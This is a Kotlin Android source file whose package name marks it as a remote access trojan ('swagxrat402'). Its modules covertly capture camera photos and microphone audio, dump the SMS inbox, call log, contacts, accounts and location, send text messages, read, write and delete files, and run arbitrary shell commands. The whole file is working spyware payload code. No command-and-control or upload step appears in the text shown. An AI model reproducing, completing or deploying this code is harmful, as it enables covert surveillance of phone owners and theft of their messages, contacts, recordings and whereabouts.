package com.swagxrat402

import android.Manifest
import android.accounts.AccountManager
import android.content.Context
import android.content.pm.PackageManager
import android.graphics.ImageFormat
import android.util.Size
import android.hardware.camera2.CameraCaptureSession
import android.hardware.camera2.CameraCharacteristics
import android.hardware.camera2.CameraDevice
import android.hardware.camera2.CameraManager
import android.hardware.camera2.CaptureRequest
import android.location.Location
import android.location.LocationListener
import android.location.LocationManager
import android.media.AudioFormat
import android.media.AudioRecord
import android.media.ImageReader
import android.media.MediaRecorder
import android.os.Bundle
import android.os.Handler
import android.os.HandlerThread
import android.provider.CallLog
import android.provider.ContactsContract
import android.provider.Telephony
import android.telephony.SmsManager
import java.io.ByteArrayOutputStream
import java.io.File
import java.util.Date
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit

object Camera {
    fun capture(ctx: Context, lens: Int = 0): ByteArray? {
        val mgr = ctx.getSystemService(Context.CAMERA_SERVICE) as CameraManager
        val id = mgr.cameraIdList.getOrNull(lens) ?: mgr.cameraIdList.firstOrNull() ?: return null
        val latch = CountDownLatch(1)
        var result: ByteArray? = null

        val ht = HandlerThread("cam").apply { start() }
        val h = Handler(ht.looper)

        val chars = mgr.getCameraCharacteristics(id)
        val map = chars.get(CameraCharacteristics.SCALER_STREAM_CONFIGURATION_MAP)
        val sizes = map?.getOutputSizes(ImageFormat.JPEG) ?: emptyArray()
        val size = sizes.filter { it.width <= 1920 }
            .maxByOrNull { it.width.toLong() * it.height }
            ?: Size(1280, 720)

        val reader = ImageReader.newInstance(size.width, size.height, ImageFormat.JPEG, 2)
        reader.setOnImageAvailableListener({ r ->
            val img = r.acquireLatestImage()
            if (img != null) {
                try {
                    val buf = img.planes[0].buffer
                    result = ByteArray(buf.remaining()).also { buf.get(it) }
                } finally {
                    img.close()
                }
            }
            latch.countDown()
        }, h)

        try {
            mgr.openCamera(id, object : CameraDevice.StateCallback() {
                override fun onOpened(cam: CameraDevice) {
                    try {
                        val req = cam.createCaptureRequest(CameraDevice.TEMPLATE_STILL_CAPTURE)
                        req.addTarget(reader.surface)
                        val afModes = chars.get(CameraCharacteristics.CONTROL_AF_AVAILABLE_MODES) ?: intArrayOf()
                        if (afModes.contains(CaptureRequest.CONTROL_AF_MODE_CONTINUOUS_PICTURE)) {
                            req.set(CaptureRequest.CONTROL_AF_MODE, CaptureRequest.CONTROL_AF_MODE_CONTINUOUS_PICTURE)
                        }
                        cam.createCaptureSession(listOf(reader.surface),
                            object : CameraCaptureSession.StateCallback() {
                                override fun onConfigured(session: CameraCaptureSession) {
                                    try {
                                        session.capture(req.build(), null, h)
                                    } catch (_: Throwable) {
                                        latch.countDown()
                                    }
                                }

                                override fun onConfigureFailed(session: CameraCaptureSession) {
                                    latch.countDown()
                                }
                            }, h)
                    } catch (_: Throwable) {
                        latch.countDown()
                    }
                }

                override fun onDisconnected(cam: CameraDevice) {
                    cam.close()
                }

                override fun onError(cam: CameraDevice, error: Int) {
                    cam.close()
                    latch.countDown()
                }
            }, h)
        } catch (_: Throwable) {
            latch.countDown()
        }

        latch.await(15, TimeUnit.SECONDS)
        try {
            reader.close()
        } catch (_: Exception) {
        }
        ht.quitSafely()
        return result
    }
}

object Mic {
    fun record(seconds: Int): ByteArray {
        val rate = 44100
        val min = AudioRecord.getMinBufferSize(
            rate, AudioFormat.CHANNEL_IN_MONO, AudioFormat.ENCODING_PCM_16BIT
        )
        if (min <= 0) return ByteArray(0)
        val rec = try {
            AudioRecord(
                MediaRecorder.AudioSource.MIC, rate,
                AudioFormat.CHANNEL_IN_MONO, AudioFormat.ENCODING_PCM_16BIT, min * 4
            )
        } catch (_: Exception) {
            return ByteArray(0)
        }
        if (rec.state != AudioRecord.STATE_INITIALIZED) {
            rec.release()
            return ByteArray(0)
        }
        val pcm = ByteArrayOutputStream()
        val buf = ByteArray(min)
        try {
            rec.startRecording()
            val end = System.currentTimeMillis() + seconds.coerceIn(1, 300) * 1000L
            while (System.currentTimeMillis() < end) {
                val n = rec.read(buf, 0, buf.size)
                if (n > 0) pcm.write(buf, 0, n)
            }
            rec.stop()
        } catch (_: Exception) {
        } finally {
            try {
                rec.release()
            } catch (_: Exception) {
            }
        }
        return wav(pcm.toByteArray(), rate, 1, 16)
    }

    private fun wav(pcm: ByteArray, rate: Int, ch: Int, bits: Int): ByteArray {
        val out = ByteArray(44 + pcm.size)
        fun put(off: Int, v: Int, bytes: Int) {
            for (k in 0 until bytes) out[off + k] = ((v ushr (8 * k)) and 0xff).toByte()
        }
        fun ascii(off: Int, s: String) {
            for (k in s.indices) out[off + k] = s[k].code.toByte()
        }
        ascii(0, "RIFF")
        put(4, 36 + pcm.size, 4)
        ascii(8, "WAVEfmt ")
        put(16, 16, 4)
        put(20, 1, 2)
        put(22, ch, 2)
        put(24, rate, 4)
        put(28, rate * ch * bits / 8, 4)
        put(32, ch * bits / 8, 2)
        put(34, bits, 2)
        ascii(36, "data")
        put(40, pcm.size, 4)
        System.arraycopy(pcm, 0, out, 44, pcm.size)
        return out
    }
}

object Data {
    fun sms(ctx: Context, limit: Int = 300): String {
        val sb = StringBuilder()
        return try {
            val c = ctx.contentResolver.query(
                Telephony.Sms.Inbox.CONTENT_URI,
                arrayOf("address", "body", "date"),
                null, null, "date DESC"
            ) ?: return "no access"
            c.use {
                var n = 0
                while (it.moveToNext() && n < limit) {
                    sb.append(it.getString(0)).append(" | ")
                        .append(Date(it.getLong(2))).append(" | ")
                        .append(it.getString(1)).append("\n")
                    n++
                }
            }
            sb.toString()
        } catch (e: Exception) {
            "sms err: ${e.message}"
        }
    }

    fun calls(ctx: Context, limit: Int = 200): String {
        val sb = StringBuilder()
        return try {
            val c = ctx.contentResolver.query(
                CallLog.Calls.CONTENT_URI,
                arrayOf(CallLog.Calls.NUMBER, CallLog.Calls.TYPE, CallLog.Calls.DATE, CallLog.Calls.DURATION),
                null, null, "${CallLog.Calls.DATE} DESC"
            ) ?: return "no access"
            c.use {
                var n = 0
                while (it.moveToNext() && n < limit) {
                    val type = when (it.getInt(1)) {
                        CallLog.Calls.INCOMING_TYPE -> "in"
                        CallLog.Calls.OUTGOING_TYPE -> "out"
                        CallLog.Calls.MISSED_TYPE -> "missed"
                        else -> "?"
                    }
                    sb.append(it.getString(0)).append(" | ").append(type).append(" | ")
                        .append(Date(it.getLong(2))).append(" | ").append(it.getLong(3)).append("s\n")
                    n++
                }
            }
            sb.toString()
        } catch (e: Exception) {
            "calls err: ${e.message}"
        }
    }

    fun contacts(ctx: Context): String {
        val sb = StringBuilder()
        return try {
            val c = ctx.contentResolver.query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                arrayOf(
                    ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                    ContactsContract.CommonDataKinds.Phone.NUMBER
                ),
                null, null, "display_name"
            ) ?: return "no access"
            c.use {
                while (it.moveToNext()) {
                    sb.append(it.getString(0)).append(" | ").append(it.getString(1)).append("\n")
                }
            }
            sb.toString()
        } catch (e: Exception) {
            "contacts err: ${e.message}"
        }
    }

    fun accounts(ctx: Context): String {
        return try {
            val am = AccountManager.get(ctx)
            val list = am.accounts
            if (list.isEmpty()) "(kosong)"
            else list.joinToString("\n") { "${it.type} | ${it.name}" }
        } catch (e: Exception) {
            "accounts err: ${e.message}"
        }
    }

    fun sendSms(ctx: Context, to: String, text: String): String {
        if (ctx.checkSelfPermission(Manifest.permission.SEND_SMS) != PackageManager.PERMISSION_GRANTED) {
            return "no SEND_SMS"
        }
        return try {
            val sm: SmsManager = if (android.os.Build.VERSION.SDK_INT >= 31) {
                ctx.getSystemService(SmsManager::class.java)
            } else {
                SmsManager.getDefault()
            }
            sm.sendTextMessage(to, null, text, null, null)
            "sent"
        } catch (e: Exception) {
            "sms fail: ${e.message}"
        }
    }

    fun location(ctx: Context): String {
        val lm = ctx.getSystemService(Context.LOCATION_SERVICE) as LocationManager
        val providers = try {
            lm.getProviders(true)
        } catch (_: Exception) {
            emptyList()
        }
        var best: Location? = providers.mapNotNull {
            try {
                lm.getLastKnownLocation(it)
            } catch (_: Exception) {
                null
            }
        }.maxByOrNull { it.time }

        if (best == null && providers.isNotEmpty()) {
            val latch = CountDownLatch(1)
            val ht = HandlerThread("loc").apply { start() }
            val h = Handler(ht.looper)
            val listener = object : LocationListener {
                override fun onLocationChanged(l: Location) {
                    best = l
                    latch.countDown()
                }

                override fun onProviderEnabled(p: String) {}
                override fun onProviderDisabled(p: String) {}

                @Deprecated("x")
                override fun onStatusChanged(p: String?, s: Int, e: Bundle?) {}
            }
            val p = providers.firstOrNull { it == LocationManager.GPS_PROVIDER } ?: providers.firstOrNull()
            if (p != null) {
                try {
                    lm.requestLocationUpdates(p, 0L, 0f, listener, h.looper)
                    latch.await(10, TimeUnit.SECONDS)
                    lm.removeUpdates(listener)
                } catch (_: Throwable) {
                }
            }
            ht.quitSafely()
        }
        val l = best ?: return "no location"
        return "lat=${l.latitude} lon=${l.longitude} acc=${l.accuracy} t=${l.time}"
    }
}

object Files {
    fun list(path: String): String {
        val f = File(path)
        val kids = f.listFiles() ?: return "cannot list $path"
        return kids.joinToString("\n") {
            "${if (it.isDirectory) "d" else "f"} ${it.length()} ${it.name}"
        }
    }

    fun read(path: String): ByteArray? {
        val f = File(path)
        if (!f.isFile || f.length() > 48L * 1024 * 1024) return null
        return try {
            f.readBytes()
        } catch (_: Exception) {
            null
        }
    }

    fun write(dir: File, name: String, data: ByteArray): String {
        return try {
            dir.mkdirs()
            val f = File(dir, name)
            f.writeBytes(data)
            "saved ${f.absolutePath} (${data.size} bytes)"
        } catch (e: Exception) {
            "write fail: ${e.message}"
        }
    }

    fun delete(path: String): String {
        val f = File(path)
        if (!f.exists()) return "not found"
        return try {
            if (f.deleteRecursively()) "deleted $path" else "delete failed"
        } catch (e: Exception) {
            "delete err: ${e.message}"
        }
    }

    fun watch(path: String): String {
        val f = File(path)
        if (!f.exists()) return "path not found"
        val kids = f.listFiles() ?: return "cannot list $path"
        val now = kids.joinToString("\n") {
            "${if (it.isDirectory) "d" else "f"} ${it.length()} ${it.name}"
        }
        val sig = kids.joinToString("|") {
            "${it.isDirectory}|${it.lastModified()}|${it.length()}"
        }
        return "watch_now:$now|sig:$sig"
    }
}

object Shell {
    fun exec(cmd: String): String {
        return try {
            val p = ProcessBuilder("sh", "-c", cmd).redirectErrorStream(true).start()
            val sb = StringBuilder()
            val t = Thread {
                try {
                    p.inputStream.bufferedReader().forEachLine { sb.appendLine(it) }
                } catch (_: Exception) {
                }
            }
            t.start()
            if (!p.waitFor(30, TimeUnit.SECONDS)) p.destroyForcibly()
            t.join(2000)
            sb.toString()
        } catch (e: Exception) {
            "err: ${e.message}"
        }
    }
}
